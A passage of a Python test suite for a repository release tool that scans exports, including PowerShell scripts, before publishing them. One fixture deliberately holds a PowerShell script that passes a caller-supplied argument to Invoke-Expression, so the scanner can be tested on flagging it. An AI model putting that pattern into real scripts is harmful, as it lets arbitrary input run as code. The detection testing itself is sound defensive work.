        self.assertLess(monotonic() - started, 20)
        with self.assertRaises(rc.AuditError) as raised:
            code, plain, *_ = workflow.powershell_views(repeated.decode(), float("inf"))
            statements = list(workflow.powershell_statements(code, float("inf")))
            workflow.powershell_path_variables(code, plain, statements, monotonic() - 1)
        self.assertEqual(str(raised.exception), "scanner-timeout")
        now = [0.0]
        scan = workflow.powershell_dynamic_invocations

        def expires_during_final_batch(*args):
            yield from scan(*args)
            now[0] = 200.0

        with patch.object(workflow, "monotonic", side_effect=lambda: now[0]), \
                patch.object(workflow, "powershell_dynamic_invocations", expires_during_final_batch), \
                self.assertRaises(rc.AuditError) as raised:
            workflow.powershell_scan(b"$p = Join-Path a b\n& $p --version", 100.0)
        self.assertEqual(str(raised.exception), "scanner-timeout")
        clone = self.root / "large"
        clone.mkdir()
        (clone / "big.ps1").write_bytes(b"Write-Host ok\n" * (workflow.POWERSHELL_MAX_BYTES // 14 + 1))
        (clone / "edge.ps1").write_bytes(b"#" * workflow.POWERSHELL_MAX_BYTES)
        scanner = rc.Scanner([])
        findings = workflow.powershell_findings(clone, scanner, ["big.ps1", "edge.ps1"], monotonic() + 60)
        self.assertEqual(findings, [{"rule_id": "powershell-too-large", "path": "big.ps1", "line": 1, "column": 1,
                                     "severity": "error"}])
        with self.assertRaises(rc.AuditError) as raised:
            workflow.powershell_findings(clone, scanner, ["edge.ps1"], monotonic() - 1)
        self.assertEqual(str(raised.exception), "scanner-timeout")

    def test_powershell_routing_replaces_the_opengrep_language_gap(self):
        self.assertEqual(workflow.scanner_requirements(["windows/install.ps1"])[0], ["gitleaks", "powershell", "trufflehog"])
        self.assertEqual(workflow.scanner_requirements(["Tools.psm1"])[0], ["gitleaks", "powershell", "trufflehog"])
        self.assertEqual(workflow.scanner_requirements(["app.js", "windows/install.ps1"])[0],
                         ["gitleaks", "opengrep", "powershell", "trufflehog"])

        (self.repo / "windows").mkdir()
        (self.repo / "windows/install.ps1").write_text(WINDOWS_INSTALLER)
        (self.repo / "app.js").write_text("console.log('ok');\n")
        self.testbed.commit("Add PowerShell installer and JavaScript")
        attempt = self.export()
        receipt = workflow.read_json(attempt / "receipt.json")
        opengrep = self.root / "opengrep"
        opengrep.write_text("#!" + sys.executable + "\nimport json, pathlib, sys\n"
                            'if sys.argv[1:] == ["--version"]:\n print("1.33.1"); sys.exit(0)\n'
                            'pathlib.Path(sys.argv[sys.argv.index("--output") + 1]).write_text('
                            'json.dumps({"results": [], "errors": [], "paths": {"scanned": ["app.js"]}}))\nsys.exit(0)\n')
        opengrep.chmod(0o700)
        with patch.object(workflow.shutil, "which", return_value=str(opengrep)):
            self.assertEqual(workflow.scan_export(attempt, "opengrep", receipt, 60, self.repo)["outcome"], "PASS")
        with patch.object(workflow.shutil, "which", return_value=None):
            result = workflow.scan_export(attempt, "powershell", receipt, 60, self.repo)
        self.assertEqual((result["outcome"], result["coverage"], result["findings"]), ("PASS", "checked", []))
        self.assertEqual(result["version"], workflow.POWERSHELL_SCANNER_VERSION)
        self.assertEqual(result["binary_sha256"], rc.sha256(Path(workflow.__file__).read_bytes()))

    def test_powershell_finding_blocks_export_until_exact_review_and_clean_installer_approves(self):
        script = self.repo / "install.ps1"
        script.write_text("param($Command)\nWrite-Host 'iex in a string is fine'\niex $Command\n")
        self.testbed.commit("Add PowerShell script with Invoke-Expression")
        with patch.object(rc, "verify", side_effect=verified):
            planned = self.assert_status(self.cli("plan"), "PASS")
            self.assertEqual(planned["required_scanners"], ["bandit", "gitleaks", "powershell", "trufflehog"])
            failed = self.assert_status(self.cli("export", "--verify"), "FAIL", "powershell-invoke-expression")
            self.assertEqual(failed["outstanding_findings"], 1)
            self.assertIn({"name": "powershell", "outcome": "FAIL"}, failed["scanners"])
            attempt = self.run / "attempts" / failed["attempt"]
            [scan] = [r for r in workflow.read_json(attempt / "scanners.json") if r["name"] == "powershell"]
            self.assertEqual(scan["findings"], [{"rule_id": "powershell-invoke-expression", "path": "install.ps1",
                                                 "line": 3, "column": 1, "severity": "error"}])
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "powershell-invoke-expression")
            self.assertFalse((self.run / "approval.json").exists())

            self.assert_status(self.review("a\nVerified synthetic PowerShell false positive.\n")[:2], "PASS")
            passed = self.assert_status(self.cli("export", "--verify"), "PASS")
            self.assertIn("powershell | PASS | candidate PowerShell source",
                          (self.run / "attempts" / passed["attempt"] / "report.md").read_text())
            script.write_text(script.read_text() + "\n")
            self.testbed.commit("Change PowerShell fixture bytes")
            self.assert_status(self.cli("export", "--verify"), "FAIL", "powershell-invoke-expression")

            script.write_text(WINDOWS_INSTALLER)
            self.testbed.commit("Replace with clean installer")
            exported = self.assert_status(self.cli("export", "--verify"), "PASS")
            self.assertIn({"name": "powershell", "outcome": "PASS"}, exported["scanners"])
            self.prepare()

    def test_record_edits_and_remote_alias_changes_are_rejected(self):
        self.export()
        self.prepare()
        self.push()
        approval = self.run / "approval.json"
        raw = approval.read_bytes()
        try:
            record = json.loads(raw)
            record["scanners"] = [{"name": "gitleaks", "result_sha256": "a" * 64}]
            approval.write_text(json.dumps(record))
            self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "scanner-selection")
        finally:
            approval.write_bytes(raw)
        self.testbed.git("remote", "add", "public", str(self.remote))
        flags = self.target_flags()
        flags[flags.index(str(self.remote))] = "public"
        self.testbed.git("remote", "set-url", "--push", "public", str(self.root / "wrong.git"))
        self.assert_status(self.cli("publish", *flags), "INCOMPLETE", "approval-target")
        self.assertFalse((self.run / "published.json").exists())

    def test_hash_prefixed_tracked_filename_is_an_exact_allowlist_entry(self):
        (self.repo / "#public.txt").write_text("Public testbed")
        self.testbed.commit("Add unusual public filename")
        attempt = self.export()
        self.assertEqual((attempt / "export/#public.txt").read_text(), "Public testbed")

    def test_private_run_id_is_redacted_in_output(self):
        result = self.assert_status(self.cli("preflight", run="HiddenPerson"), "PASS")
        self.assertNotIn("HiddenPerson", json.dumps(result))
        self.assertTrue(result["run"].startswith("[path-"))

    def test_the_push_sends_the_receipt_head_when_the_source_head_moves_after_approval(self):
        attempt = self.export()
        receipt_head = workflow.read_json(attempt / "receipt.json")["export_head"]
        self.prepare()
        (self.repo / "later.txt").write_text("Later\n")
        self.testbed.commit("Move mutable HEAD")
        self.push()
        self.assertEqual(self.remote_head(), receipt_head)

    def test_agent_state_notes_are_excluded_without_excluding_application_source(self):
        (self.repo / "STATE_private.md").write_text("Local agent state")
        (self.repo / "state.py").write_text("value = 4\n")
        self.testbed.commit("Separate app source from agent notes")
        attempt = self.export()
        self.assertEqual((attempt / "export/state.py").read_text(), "value = 4\n")
        self.assertFalse((attempt / "export/STATE_private.md").exists())

    def test_unplanned_tracked_symlinks_do_not_block_planned_snapshot(self):
        (self.repo / "before-link").symlink_to("README.md")
        self.testbed.git("add", "before-link")
        self.testbed.git("commit", "-q", "-m", "Add unsupported source link")
        self.assert_status(self.cli("plan"), "PASS")
        self.assertNotIn("before-link", (self.run / "public-export.txt").read_text().splitlines())
        (self.repo / "after-link").symlink_to("README.md")
        self.testbed.git("add", "after-link")
        self.testbed.git("commit", "-q", "-m", "Add unplanned source link")
        with patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("check", "--verify"), "PASS")
            self.assert_status(self.cli("export", "--verify"), "PASS")
        (self.run / "public-export.txt").write_text((self.run / "public-export.txt").read_text() + "after-link\n")
        self.assert_status(self.cli("check", "--verify"), "INCOMPLETE", "allowlist-file")

    def test_cli_legacy_audit_accepts_repository_named_check(self):
        target = self.root / "check"
        self.repo.rename(target)
        process = subprocess.run([sys.executable, rc.__file__, "check", "--denylist", str(self.testbed.denylist),
                                  "--reports", str(self.root / "legacy-reports"), "--verify"],
                                 cwd=self.root, capture_output=True, text=True)
        self.assertEqual(process.returncode, 0, process.stdout + process.stderr)
        self.assertEqual(json.loads(process.stdout)["outcome"], "PASS")

    def test_dependency_triage_clears_preflight_and_carries_to_next_plan(self):
        self.fake_dependencies("package-lock.json")
        package = {"name": "testbed", "version": "1.0.0", "license": "MIT", "dependencies": {"example": "^1.0.0"}}
        lock = {"lockfileVersion": 3, "name": "testbed", "version": "1.0.0", "packages": {
            "": package, "node_modules/example": {"version": "1.0.0", "license": "MIT",
                "resolved": "https://registry.npmjs.org/example/-/example-1.0.0.tgz",
                "integrity": "sha512-" + "A" * 86 + "=="}}}
        (self.repo / "package.json").write_text(json.dumps(package))
        (self.repo / "package-lock.json").write_text(json.dumps(lock))
        self.testbed.commit("Add source dependency declarations")
        preflight = self.assert_status(self.cli("preflight"), "FAIL")
        finding = next(f for f in preflight["findings"] if f["kind"] == "npm-source-declarations-review")
        review = {**{k: finding[k] for k in ("scope", "kind", "path", "fingerprint")},
                  "reason": "Reviewed exact source and dependency declarations.",
                  "file_sha256": rc.sha256((self.repo / "package.json").read_bytes())}
        (self.run / "triage.json").write_text(json.dumps([review]))
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            self.assert_status(self.cli("check", "--verify"), "PASS")
            self.assert_status(self.cli("export", "--verify"), "PASS")
            self.assert_status(self.cli("plan", run="second"), "PASS")
            self.assert_status(self.cli("check", "--verify", run="second"), "PASS")
        (self.repo / "package.json").write_text(json.dumps(package) + "\n")
        self.assert_status(self.cli("check", "--verify"), "INCOMPLETE", "preflight-not-pass")

    def test_shallow_source_cannot_skip_historical_attribution(self):
        (self.repo / "NOTICE").write_text("Required historical attribution\n")
        self.testbed.commit("Add historical attribution")
        self.testbed.git("rm", "NOTICE")
        self.testbed.git("commit", "-q", "-m", "Remove attribution from current tree")
        shallow = self.root / "shallow"
        subprocess.run(["git", "clone", "--quiet", "--depth", "1", self.repo.as_uri(), str(shallow)],
                       check=True, capture_output=True)
        self.repo = shallow
        self.assertEqual(rc.git(shallow, "rev-parse", "--is-shallow-repository").strip(), b"true")
        self.assert_status(self.cli("preflight"), "INCOMPLETE", "source-shallow")
        self.assert_status(self.cli("plan"), "INCOMPLETE", "source-shallow")

    def test_interrupted_previous_plan_does_not_block_new_runs(self):
        runs = self.run.parent
        for name, plan_written in (("interrupted-allowlist", False), ("interrupted-triage", True)):
            previous = runs / name
            previous.mkdir(parents=True)
            (previous / "public-export.txt").write_text("README.md\n")
            if plan_written:
                (previous / "plan.json").write_text('{"scanners":[]}')
        result = self.assert_status(self.cli("plan"), "PASS")
        self.assertIn("README.md", result["allowlist_diff"]["added"])
        self.assertEqual(workflow.read_json(self.run / "triage.json"), [])

    def test_local_source_destinations_are_refused_before_staging(self):
        self.enterContext(patch.object(workflow.GITHUB, "gh", side_effect=AssertionError("Unexpected GitHub lookup")))
        source_push = self.root / "source with spaces.git"
        subprocess.run(["git", "init", "-q", "--bare", str(source_push)], check=True, capture_output=True)
        alias = self.root / "source-alias"
        alias.symlink_to(self.repo, target_is_directory=True)
        linked = self.root / "linked"
        self.testbed.git("worktree", "add", "--detach", str(linked), "HEAD")
        self.testbed.git("remote", "add", "origin", "https://github.com/Example/Project.git")
        self.testbed.git("remote", "set-url", "--push", "origin", str(source_push))
        self.testbed.git("remote", "set-url", "--add", "--push", "origin", "ssh://git@github.com/Example/Push.git")
        self.testbed.git("remote", "add", "upstream", "ssh://git@ssh.github.com:443/Example/Upstream.git")
        self.testbed.git("config", "branch.main.remote", "upstream")
        self.testbed.git("remote", "add", "public", str(self.remote))
        self.export()
        for target in (".", ".git", alias.as_uri(), str(linked), str(source_push), source_push.as_uri(),
                       str(source_push.with_suffix("")), "git@github.com:example/project",
                       "https://github.com/example/push", "https://github.com/example/upstream"):
            with self.subTest(target=target):
                self.assert_status(self.cli("approve", *self.target_flags(target)), "INCOMPLETE", "target-is-source")
                self.assertFalse((self.run / "approval.json").exists())
                self.assertFalse((self.run / "release.git").exists())
        self.assert_status(self.cli("approve", *self.target_flags("public")), "PASS")
        self.assertTrue((self.run / "release.git").is_dir())

    def test_source_url_rewrite_cannot_split_destination_lookup_and_push(self):
        attempt = self.export()
        redirected = self.root / "redirected.git"
        subprocess.run(["git", "init", "-q", "--bare", str(redirected)], check=True, capture_output=True)
        self.testbed.git("config", "url." + str(redirected) + ".insteadOf", str(self.remote))
        self.prepare()
        self.push()
        self.assert_status(self.cli("publish", *self.target_flags()), "PASS")
        export = attempt / "export"
        head = workflow.read_json(attempt / "receipt.json")["export_head"]
        self.assertEqual(rc.git(export, "ls-remote", "--refs", str(self.remote), "refs/heads/main").decode().split("\t")[0], head)
        self.assertEqual(rc.git(export, "ls-remote", "--refs", str(redirected)), b"")

    def test_initial_allowlist_can_exclude_unsupported_private_ecosystem(self):
        (self.repo / "Cargo.toml").write_text('[package]\nname = "private-part"\nversion = "0.1.0"\n')
        self.testbed.commit("Add unrelated private ecosystem")
        self.assert_status(self.cli("preflight"), "INCOMPLETE")
        selected = [p for p in workflow.proposed_paths(self.repo, self.testbed.manifest) if p != "Cargo.toml"]
        (self.run / "public-export.txt").write_text("".join(p + "\n" for p in selected))
        self.assert_status(self.cli("plan"), "PASS")
        with patch.object(rc, "verify", side_effect=verified):
            result = self.assert_status(self.cli("export", "--verify"), "PASS")
        self.assertFalse((self.run / "attempts" / result["attempt"] / "export/Cargo.toml").exists())

    def test_destination_timeout_is_incomplete_and_releases_run_lock(self):
        self.export()
        original = subprocess.run
        def stall_lookup(argv, **kwargs):
            if "ls-remote" in argv:
                self.assertEqual(kwargs.get("timeout"), 300)
                raise subprocess.TimeoutExpired(argv, kwargs["timeout"])
            return original(argv, **kwargs)
        with patch.object(rc.subprocess, "run", side_effect=stall_lookup):
            self.assert_status(self.cli("approve", *self.target_flags()), "INCOMPLETE", "workflow-incomplete")
        self.assertFalse((self.run / ".lock").exists())
        self.prepare()
        self.push()
        with patch.object(rc.subprocess, "run", side_effect=stall_lookup):
            self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "workflow-incomplete")
        self.assertFalse((self.run / ".lock").exists())
        self.assertFalse((self.run / "published.json").exists())

    def test_files_left_by_a_dead_process_do_not_strand_the_run(self):
        self.run.mkdir(parents=True)
        (self.run / ".lock").touch()
        (self.run / ".plan.json.half-written").write_text("{")
        self.assert_status(self.cli("plan"), "PASS")
        self.assertFalse((self.run / ".lock").exists())
        with (self.run / ".lock").open("w") as live:
            fcntl.flock(live, fcntl.LOCK_EX)
            self.assert_status(self.cli("preflight"), "INCOMPLETE", "run-locked")
        self.assert_status(self.cli("preflight"), "PASS")

    def test_run_state_defaults_to_the_private_user_state_folder(self):
        home = self.root / "home"
        with patch.dict(os.environ, {"HOME": str(home), "XDG_STATE_HOME": "relative/state"}):
            self.assert_status(self.cli("preflight"), "PASS")
            run = workflow.run_directory(self.repo, "first")
        runs = home / ".local/state/coldrelease/runs"
        self.assertEqual(run.parent.parent, runs)
        self.assertTrue(run.parent.name.startswith("repo-"))
        self.assertTrue(any(p.match("preflight-*.json") for p in run.iterdir()))
        for folder in (run, run.parent, runs, runs.parent):
            self.assertEqual(folder.stat().st_mode & 0o777, 0o700, folder)
        self.assertFalse((self.repo / ".coldrelease").exists())

    def test_run_state_folder_name_stays_short_for_a_long_source_name(self):
        long_repo = self.root / ("r" * 250)
        self.repo.rename(long_repo)
        self.repo = self.testbed.repo = long_repo
        self.assert_status(self.cli("preflight"), "PASS")
        source_id = workflow.run_directory(long_repo, "first").parent.name
        self.assertEqual(source_id, "r" * 64 + "-" + rc.sha256(os.fsencode(long_repo))[:12])

    def test_run_state_inside_the_source_is_refused(self):
        with patch.dict(os.environ, {"XDG_STATE_HOME": str(self.repo / "state")}):
            self.assert_status(self.cli("preflight"), "INCOMPLETE", "run-state-inside-source")
        self.assertFalse((self.repo / "state").exists())

    def test_legacy_source_run_is_still_read_and_used_as_a_baseline(self):
        self.assert_status(self.cli("plan"), "PASS")
        legacy = self.repo / ".coldrelease/runs/first"
        legacy.parent.mkdir(parents=True)
        self.run.rename(legacy)
        self.assertEqual(workflow.run_directory(self.repo, "first", read_only=True), legacy)
        status = self.assert_status(self.cli("status", "--json"), "PASS")
        self.assertEqual((status["state"], status["has_plan"]), ("legacy-read-only", True))
        (self.repo / "NEW.md").write_text("New public file\n")
        self.testbed.commit("Add a file")
        planned = self.assert_status(self.cli("plan", run="second"), "PASS")
        self.assertEqual(planned["allowlist_diff"], {"added": ["NEW.md"], "removed": []})
        self.assertFalse(workflow.run_directory(self.repo, "second").is_relative_to(self.repo))

    def test_legacy_source_run_refuses_writes_until_state_is_external(self):
        self.assert_status(self.cli("plan"), "PASS")
        legacy = self.repo / ".coldrelease/runs/first"
        legacy.parent.mkdir(parents=True)
        self.run.rename(legacy)

        def snapshot():
            return {p.relative_to(legacy): (p.stat().st_mtime_ns, p.read_bytes() if p.is_file() else None)
                    for p in (legacy, *legacy.rglob("*"))}

        before = snapshot()
        for command in ("preflight", "plan", "check", "export", "review", "approve", "publish",
                        "ship", "confirm-public", "prune", "sanitize", "release"):
            with self.subTest(command=command), patch.object(rc, "verify", side_effect=verified):
                flags = ["--keep", "0"] if command == "prune" else []
                result = self.cli(command, *self.target_flags(), *flags)
                self.assertTrue(snapshot() == before, "legacy run changed")
                self.assert_status(result, "INCOMPLETE", "run-state-inside-source")
                self.assertFalse(self.run.exists())

        shutil.copytree(legacy, self.run)
        with patch.object(rc, "verify", side_effect=verified):
            exported = self.assert_status(self.cli("export", "--verify"), "PASS")
        self.assertTrue((self.run / "attempts" / exported["attempt"] / "receipt.json").is_file())
        self.assertEqual(snapshot(), before)

    def test_export_retention_prunes_oldest_unbound_attempts_across_runs(self):
        with patch.object(workflow, "EXPORT_ATTEMPT_LIMIT", 3, create=True):
            first = self.export()
            self.prepare()
            receipt = (first / "receipt.json").read_bytes()
            older = self.export(run="older")
            newer = self.export(run="newer")
            self.assertTrue(older.is_dir())
            latest = self.export(run="latest")
        self.assertFalse(older.exists())
        self.assertFalse((older.parent.parent / "export.json").exists())
        self.assertTrue(newer.is_dir())
        self.assertTrue(latest.is_dir())
        self.assertEqual((first / "receipt.json").read_bytes(), receipt)

    def test_export_retention_reports_protected_evidence_over_byte_budget(self):
        approved = self.export()
        self.prepare()
        receipt = (approved / "receipt.json").read_bytes()
        unbound = self.export(run="unbound")
        diagnostic = io.StringIO()
        with patch.object(workflow, "EXPORT_ATTEMPT_BYTES", 1, create=True), redirect_stderr(diagnostic):
            latest = self.export(run="latest")
        self.assertFalse(unbound.exists())
        self.assertTrue(latest.is_dir())
        self.assertEqual((approved / "receipt.json").read_bytes(), receipt)
        self.assertIn("protected export evidence exceeds the retention budget", diagnostic.getvalue())

    def test_export_retention_preserves_latest_export_for_each_target(self):
        with patch.object(workflow, "EXPORT_ATTEMPT_LIMIT", 2, create=True):
            oldest = self.export(run="oldest", target=self.remote)
            other = self.export(run="other", target=self.root / "other.git")
            latest = self.export(run="latest", target=self.remote)
        self.assertFalse(oldest.exists())
        self.assertTrue(other.is_dir())
        self.assertTrue(latest.is_dir())

    def test_prune_removes_only_unbound_attempts_of_one_run(self):
        with patch.object(rc, "verify", side_effect=verified), patch.object(workflow, "scan_export", side_effect=self.passing_scan):
            self.assert_status(self.cli("plan", "--scanner", "gitleaks"), "PASS")
            checked = self.assert_status(self.cli("check", "--verify"), "PASS")["attempt"]
            first = self.assert_status(self.cli("export", "--verify"), "PASS")["attempt"]
            approved = self.assert_status(self.cli("export", "--verify"), "PASS")["attempt"]
            self.prepare()
            self.push()
            current = self.assert_status(self.cli("export", "--verify"), "PASS")["attempt"]
            self.assert_status(self.cli("plan", run="other"), "PASS")
            other = self.assert_status(self.cli("check", "--verify", run="other"), "PASS")["attempt"]
        attempts = self.run / "attempts"
        protected = {approved, current}

        def prune(keep):
            output = io.StringIO()
            with redirect_stdout(output):
                code = rc.main(["prune", str(self.repo), "--run", "first", "--keep", str(keep)])
            return code, json.loads(output.getvalue())

        removed = self.assert_status(prune(1), "PASS")
        self.assertEqual(removed["removed"], [checked])
        self.assertEqual({p.name for p in attempts.iterdir()}, protected | {first})
        removed = self.assert_status(prune(0), "PASS")
        self.assertEqual((removed["removed"], set(removed["kept"])), ([first], protected))
        self.assertEqual({p.name for p in attempts.iterdir()}, protected)
        for name in ("approval.json", "plan.json", "public-export.txt"):
            self.assertTrue((self.run / name).is_file(), name)
        self.assertTrue((attempts / approved / "receipt.json").is_file())
        self.assertTrue((workflow.run_directory(self.repo, "other") / "attempts" / other).is_dir())
        self.assert_status(self.cli("publish", *self.target_flags()), "INCOMPLETE", "approval-receipt")

    def test_prune_requires_a_run_and_a_valid_keep_count(self):
        output = io.StringIO()
        with redirect_stdout(output):
            code = rc.main(["prune", str(self.repo), "--run", "first"])
        self.assert_status((code, json.loads(output.getvalue())), "INCOMPLETE", "keep-required")
        self.assert_status(self.cli("preflight", "--keep", "1"), "INCOMPLETE", "keep-selection")
        with redirect_stderr(io.StringIO()), self.assertRaises(SystemExit):
            rc.main(["prune", str(self.repo), "--run", "first", "--keep", "-1"])
        output = io.StringIO()
        with redirect_stdout(output):
            code = rc.main(["prune", str(self.repo), "--run", "first", "--keep", "0"])
        self.assert_status((code, json.loads(output.getvalue())), "INCOMPLETE", "run-missing")


if __name__ == "__main__":
    unittest.main()
